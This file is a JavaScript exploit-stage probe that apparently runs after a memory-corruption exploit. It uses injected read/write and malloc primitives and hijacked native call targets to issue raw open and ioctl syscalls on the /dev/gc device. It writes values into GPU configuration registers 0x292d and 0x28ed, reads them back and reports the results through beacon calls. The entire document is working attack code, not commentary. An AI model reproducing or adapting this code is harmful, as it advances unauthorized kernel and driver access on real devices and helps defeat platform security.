// probe495 — did SET_CONFIG_REG commit 0x292d and 0x28ed?
// R1 SET 0x292d=0xffffffff | R2 copyreg(0x292d) | R3 RD
// R4 SET 0x28ed=0x64de0005 | R5 copyreg(0x28ed) | R6 RD
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1, w = -1, pt = -1;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function setset(reg, value) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0xc0016800); write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value); write32(F + 0x10, 0xc0031000);
}
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg); write32(F + 0x14, 0); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 8;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) { setset(0x292d, 0xffffffff); return [FR('s1'), CL('x1'), ER]; }
  if (R === 2) { copyreg(0x292d); return [FR('c1'), CL('y1'), ER]; }
  if (R === 3) return [RD('r1'), ER];
  if (R === 4) { setset(0x28ed, 0x64de0005); return [FR('s2'), CL('x2'), ER]; }
  if (R === 5) { copyreg(0x28ed); return [FR('c2'), CL('y2'), ER]; }
  if (R === 6) return [RD('r2'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P495O', `fd=${fd}`); return false; }
  if (R === 3) { w = oracle(); beacon('P495W', `292d=0x${w.toString(16)}`); return false; }
  if (R === 6) { pt = oracle(); beacon('P495P', `28ed=0x${pt.toString(16)}`); return false; }
  if (R === 7) { beacon('P495', `292d=0x${w.toString(16)}|28ed=0x${pt.toString(16)}|wOK=${w === 0xffffffff ? 1 : 0}|ptOK=${pt === 0x64de0005 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
